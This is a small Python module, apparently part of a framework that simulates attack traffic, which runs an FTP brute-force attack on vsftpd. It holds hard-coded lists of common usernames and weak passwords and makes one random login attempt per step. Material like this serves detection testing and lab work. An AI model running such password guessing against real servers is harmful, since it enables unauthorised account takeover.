"""FTP brute force against vsftpd: one login attempt per step, from a seeded wordlist."""
from bots.common import ftp_session

ATTACK_TYPE = "ftp_brute"
DEFAULT_RATE = 1.0
TARGET_KEYS = ("ftp",)
EVENTS_PER_ACTION = 1.0

USERS = ["ftp", "anonymous", "admin", "root", "test", "user", "backup", "www-data", "uploader", "guest",
         "ftpuser", "alice", "bob", "Admin"]
PASSWORDS = ["ftp", "password", "admin", "123456", "root", "letmein", "changeme", "welcome1",
             "anonymous", "qwerty", "12345678", "abc123", "toor", "secret", "password1", "Passw0rd"]


def step(ctx):
    with ftp_session(ctx) as ftp:
        ftp.login(ctx.rng.choice(USERS), ctx.rng.choice(PASSWORDS))
